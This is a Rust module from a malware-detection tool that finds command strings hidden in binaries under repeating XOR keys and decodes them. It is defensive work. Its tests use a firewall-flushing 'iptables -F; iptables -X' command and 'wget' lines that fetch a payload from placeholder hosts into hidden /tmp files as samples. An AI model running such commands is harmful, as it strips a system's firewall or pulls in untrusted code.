//! Text hidden under a repeating XOR key, found by the plaintext a rule names.
//!
//! A `type: encoded` rule with `key: repeating-8` says: look for this text
//! under any key of eight bytes. The key is never searched for. XORing each
//! byte with the one a key's length further on cancels a repeating key
//! (`c[i] ^ c[i+n] == p[i] ^ p[i+n]`), so the file is swept once per key
//! length for the same XOR of every rule's text, all of them in one pass.
//! Where one is found the key follows from the text, and the whole string
//! around it is decoded and added to the report's strings, where the rule,
//! and any other, matches it as it reads.
//!
//! The sweep costs under a tenth of a nanosecond a byte for a handful of
//! texts (3 ms for two in a 43 MB library) and only runs for a file type
//! some rule of that key length is written for.

use aho_corasick::AhoCorasick;
use memchr::memmem;
use serde::{Deserialize, Serialize};

use crate::composite_rules::FileType;

/// The key schedule a `type: encoded` rule names with `key:`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Deserialize, Serialize)]
pub(crate) enum KeySchedule {
    /// One key byte, repeated.
    #[serde(rename = "repeating-1")]
    Repeating1,
    /// A key of two bytes, repeated.
    #[serde(rename = "repeating-2")]
    Repeating2,
    /// A key of four bytes, repeated.
    #[serde(rename = "repeating-4")]
    Repeating4,
    /// A key of eight bytes, repeated.
    #[serde(rename = "repeating-8")]
    Repeating8,
    /// A key of sixteen bytes, repeated.
    #[serde(rename = "repeating-16")]
    Repeating16,
}

impl KeySchedule {
    /// Longest key any schedule repeats.
    const MAX_PERIOD: usize = Self::Repeating16.period();

    /// Bytes after which the key repeats.
    pub(crate) const fn period(self) -> usize {
        match self {
            Self::Repeating1 => 1,
            Self::Repeating2 => 2,
            Self::Repeating4 => 4,
            Self::Repeating8 => 8,
            Self::Repeating16 => 16,
        }
    }

    /// Why `text` cannot be found under this schedule, when it cannot: the
    /// part of it the key does not cancel is too short, or too regular, to
    /// tell it from ordinary data.
    pub(crate) fn refuses(self, text: &str) -> Option<&'static str> {
        let delta = delta_of(text.as_bytes(), self.period());
        if delta.len() < MIN_DELTA {
            return Some("the text must be at least eight bytes longer than the key");
        }
        let mut seen = [false; 256];
        for &byte in &delta {
            seen[usize::from(byte)] = true;
        }
        (seen.iter().filter(|&&used| used).count() < MIN_DELTA_VALUES)
            .then_some("the text repeats with the key's length, as padding and tables do")
    }
}

/// Bytes of a text the key does not cancel that a search needs: eight random
/// bytes equal a given eight once in 2^64 places.
const MIN_DELTA: usize = 8;
/// Byte values those bytes must take: a run of one value is in every file.
const MIN_DELTA_VALUES: usize = 4;
/// Bytes swept at a time.
const CHUNK: usize = 64 * 1024;
/// Most strings decoded for one key length in one file.
const MAX_STRINGS: usize = 64;
/// Most bytes decoded either side of the text a rule named.
const MAX_REACH: usize = 2048;
/// Texts up to which each is sought by itself: a substring search is
/// thirteen times as fast as an automaton of them all, per text.
const MAX_EACH: usize = 8;

/// How the texts of one key length are sought in what the key leaves of a
/// file.
#[derive(Debug)]
enum Search {
    /// Each by itself, in the order of the texts.
    Each(Vec<memmem::Finder<'static>>),
    /// All at once.
    Together(AhoCorasick),
}

impl Search {
    fn new(deltas: &[Vec<u8>]) -> Option<Self> {
        if deltas.len() > MAX_EACH {
            return AhoCorasick::new(deltas).ok().map(Self::Together);
        }
        let each = deltas
            .iter()
            .map(|delta| memmem::Finder::new(delta).into_owned());
        Some(Self::Each(each.collect()))
    }

    /// Add to `hits` where each text's remains start in `delta`, and which
    /// text.
    fn find(&self, delta: &[u8], hits: &mut Vec<(usize, usize)>) {
        match self {
            Self::Each(finders) => {
                for (text, finder) in finders.iter().enumerate() {
                    hits.extend(finder.find_iter(delta).map(|at| (at, text)));
                }
            }
            Self::Together(all) => hits.extend(
                all.find_overlapping_iter(delta)
                    .map(|hit| (hit.start(), hit.pattern().as_usize())),
            ),
        }
    }
}

/// `text` XORed with itself `period` bytes on: what a repeating key of that
/// length leaves of it.
fn delta_of(text: &[u8], period: usize) -> Vec<u8> {
    text.iter()
        .zip(text.iter().skip(period))
        .map(|(a, b)| a ^ b)
        .collect()
}

/// The texts sought under keys of one length.
#[derive(Debug)]
struct Period {
    period: usize,
    /// The texts, and the search for what the key leaves of each.
    texts: Vec<Box<[u8]>>,
    search: Search,
    /// The longest of those, in bytes.
    longest: usize,
    /// The file types some rule naming one of the texts is for.
    types: Vec<FileType>,
}

/// A string found under a key.
#[derive(Debug, PartialEq, Eq)]
pub(crate) struct Keyed {
    /// Where the string starts in the file.
    pub(crate) offset: u64,
    /// The string as it reads.
    pub(crate) text: String,
}

/// Every text the loaded rules seek under a key, by key length.
#[derive(Debug, Default)]
pub(crate) struct KeyedTexts {
    periods: Vec<Period>,
}

impl KeyedTexts {
    /// The search for `sought`: each text, its schedule, and the file types
    /// its rule is for. A text its schedule [refuses](KeySchedule::refuses)
    /// is left out.
    pub(crate) fn new<'a>(
        sought: impl IntoIterator<Item = (KeySchedule, &'a str, &'a [FileType])>,
    ) -> Self {
        let mut by_period: Vec<(usize, Vec<Box<[u8]>>, Vec<FileType>)> = Vec::new();
        for (schedule, text, types) in sought {
            if schedule.refuses(text).is_some() {
                continue;
            }
            let period = schedule.period();
            let at = by_period
                .iter()
                .position(|(known, ..)| *known == period)
                .unwrap_or_else(|| {
                    by_period.push((period, Vec::new(), Vec::new()));
                    by_period.len() - 1
                });
            let (_, texts, for_types) = &mut by_period[at];
            if !texts.iter().any(|known| **known == *text.as_bytes()) {
                texts.push(text.as_bytes().into());
            }
            for file_type in types {
                if !for_types.contains(file_type) {
                    for_types.push(*file_type);
                }
            }
        }
        let periods = by_period
            .into_iter()
            .filter_map(|(period, texts, types)| {
                let deltas: Vec<Vec<u8>> =
                    texts.iter().map(|text| delta_of(text, period)).collect();
                Some(Period {
                    period,
                    longest: deltas.iter().map(Vec::len).max()?,
                    search: Search::new(&deltas)?,
                    texts,
                    types,
                })
            })
            .collect();
        Self { periods }
    }

    /// Whether no rule seeks a text under a key.
    pub(crate) fn is_empty(&self) -> bool {
        self.periods.is_empty()
    }

    /// The strings of `data`, a file of type `file_type`, that hold a sought
    /// text under a key, decoded, in file order.
    pub(crate) fn decode(&self, data: &[u8], file_type: FileType) -> Vec<Keyed> {
        let mut found: Vec<Keyed> = Vec::new();
        for period in &self.periods {
            if FileType::rule_applies_to(&period.types, file_type) {
                period.decode(data, &mut found);
            }
        }
        found.sort_by_key(|keyed| keyed.offset);
        found.dedup();
        found
    }
}

impl Period {
    /// Add to `found` the strings of `data` that hold one of the texts.
    fn decode(&self, data: &[u8], found: &mut Vec<Keyed>) {
        let swept = data.len().saturating_sub(self.period);
        let mut delta = vec![0_u8; CHUNK.min(swept)];
        let (mut hits, mut start, mut strings) = (Vec::new(), 0_usize, 0_usize);
        while start < swept {
            let len = CHUNK.min(swept - start);
            let (near, far) = (&data[start..], &data[start + self.period..]);
            for ((out, a), b) in delta.iter_mut().zip(near).zip(far) {
                *out = a ^ b;
            }
            hits.clear();
            self.search.find(&delta[..len], &mut hits);
            // A text that ends in the stretch swept again was found in the
            // chunk before.
            let again = if start == 0 { 0 } else { self.longest - 1 };
            for &(at, text) in &hits {
                let ends = at + self.texts.get(text).map_or(0, |text| text.len()) - self.period;
                let Some(keyed) = (ends > again)
                    .then(|| self.read(data, start + at, text))
                    .flatten()
                else {
                    continue;
                };
                found.push(keyed);
                strings += 1;
                if strings == MAX_STRINGS {
                    tracing::debug!(
                        period = self.period,
                        "keyed text: most strings for one key length reached"
                    );
                    return;
                }
            }
            if start + len == swept {
                return;
            }
            // Never backwards: a chunk is longer than any text.
            start += len - (self.longest - 1).min(len - 1);
        }
    }

    /// The string around text number `text` at `at`, under the key the text
    /// gives. `None` when the key is zero: the text is there as it reads,
    /// and the string extractor has it.
    fn read(&self, data: &[u8], at: usize, text: usize) -> Option<Keyed> {
        let plain = self.texts.get(text)?;
        let cipher = data.get(at..at.checked_add(plain.len())?)?;
        let mut key = [0_u8; KeySchedule::MAX_PERIOD];
        let key = key.get_mut(..self.period)?;
        for ((key, cipher), plain) in key.iter_mut().zip(cipher).zip(plain.iter()) {
            *key = cipher ^ plain;
        }
        if key.iter().all(|&byte| byte == 0) {
            return None;
        }
        // The key byte for a place: the text starts the key at `at`.
        let key_at = |place: usize| key[(place + self.period - at % self.period) % self.period];
        // The string goes on while it reads as text. A zero byte is taken
        // for the padding around the string, not for text that equals its
        // key byte.
        let reads = |place: &usize| {
            data[*place] != 0
                && matches!(
                    data[*place] ^ key_at(*place),
                    0x20..=0x7e | b'\t' | b'\n' | b'\r'
                )
        };
        let first = (at.saturating_sub(MAX_REACH)..at)
            .rev()
            .take_while(reads)
            .last()
            .unwrap_or(at);
        let end = at + plain.len();
        let last = (end..data.len().min(end.saturating_add(MAX_REACH)))
            .take_while(reads)
            .last()
            .map_or(end, |place| place + 1);
        let text = (first..last).map(|place| char::from(data[place] ^ key_at(place)));
        Some(Keyed {
            offset: first as u64,
            text: text.collect(),
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const COMMAND: &str = "iptables -F; iptables -X";

    /// `text` under `key`, the key starting at the text's first byte.
    fn under(key: &[u8], text: &str) -> Vec<u8> {
        text.bytes()
            .zip(key.iter().cycle())
            .map(|(byte, key)| byte ^ key)
            .collect()
    }

    fn sought(schedule: KeySchedule, text: &str) -> KeyedTexts {
        KeyedTexts::new([(schedule, text, [FileType::Elf].as_slice())])
    }

    #[test]
    fn a_command_under_any_key_is_read_whole_wherever_it_sits() {
        let search = sought(KeySchedule::Repeating8, COMMAND);
        let key = [0x91, 0x02, 0xfe, 0x47, 0x33, 0xa0, 0x5c, 0x0d];
        // The string is longer than the text the rule named, and sits at
        // every alignment and across a chunk's end.
        let whole = format!("sh -c '{COMMAND}' >/dev/null");
        for lead in [0, 1, 7, 8, 13, CHUNK - 20, CHUNK - 3, CHUNK + 5] {
            let mut data = vec![0_u8; lead];
            data.extend(under(&key, &whole));
            data.extend([0_u8; 40]);
            let found = search.decode(&data, FileType::Elf);
            assert_eq!(
                found,
                [Keyed {
                    offset: lead as u64,
                    text: whole.clone()
                }],
                "lead {lead}"
            );
        }
    }

    #[test]
    fn every_key_length_finds_its_text() {
        for (schedule, key) in [
            (KeySchedule::Repeating1, &[0x5a_u8][..]),
            (KeySchedule::Repeating2, &[0x5a, 0xc3]),
            (KeySchedule::Repeating4, &[0x5a, 0xc3, 0x11, 0x80]),
            (
                KeySchedule::Repeating16,
                b"\x5a\xc3\x11\x80\x07\xe2\x39\x44\xb1\x6d\xf8\x1c\x95\x2e\x73\xaa",
            ),
        ] {
            let mut data = vec![0xff_u8; 33];
            data.extend(under(key, COMMAND));
            let found = sought(schedule, COMMAND).decode(&data, FileType::Elf);
            assert_eq!(found.len(), 1, "{schedule:?}");
            assert!(found[0].text.contains(COMMAND), "{schedule:?} {found:?}");
        }
    }

    #[test]
    fn many_texts_are_sought_together_and_each_is_found() {
        let texts: Vec<String> = (0..MAX_EACH + 3)
            .map(|n| format!("wget http://host{n}.example/payload -O /tmp/.x{n}"))
            .collect();
        let types = [FileType::Elf];
        let search = KeyedTexts::new(
            texts
                .iter()
                .map(|text| (KeySchedule::Repeating4, text.as_str(), types.as_slice())),
        );
        let mut data = Vec::new();
        for (n, text) in texts.iter().enumerate() {
            data.extend(under(&[0x40 + n as u8, 0x9c, 0x17, 0xe2], text));
            data.extend([0_u8; 9]);
        }
        let found = search.decode(&data, FileType::Elf);
        let read: Vec<&str> = found.iter().map(|keyed| keyed.text.as_str()).collect();
        assert_eq!(read, texts);
    }

    #[test]
    fn text_as_it_reads_is_left_to_the_string_extractor() {
        let search = sought(KeySchedule::Repeating8, COMMAND);
        assert!(search.decode(COMMAND.as_bytes(), FileType::Elf).is_empty());
    }

    #[test]
    fn a_file_type_no_rule_is_for_is_not_swept() {
        let search = sought(KeySchedule::Repeating8, COMMAND);
        let data = under(&[1, 2, 3, 4, 5, 6, 7, 8], COMMAND);
        assert!(search.decode(&data, FileType::Pe).is_empty());
        assert_eq!(search.decode(&data, FileType::Elf).len(), 1);
    }

    #[test]
    fn a_text_too_short_or_too_regular_is_refused() {
        assert!(KeySchedule::Repeating8.refuses("iptables -F").is_some());
        assert!(
            KeySchedule::Repeating4
                .refuses("abcdabcdabcdabcdabcd")
                .is_some()
        );
        assert!(KeySchedule::Repeating8.refuses(COMMAND).is_none());
        assert!(sought(KeySchedule::Repeating8, "iptables -F").is_empty());
    }

    #[test]
    fn runs_and_noise_hold_no_text() {
        let search = sought(KeySchedule::Repeating4, COMMAND);
        let mut data = vec![0_u8; 3 * CHUNK];
        data.extend((0..3 * CHUNK).map(|i| (i.wrapping_mul(2_654_435_761) >> 13) as u8));
        assert!(search.decode(&data, FileType::Elf).is_empty());
    }
}
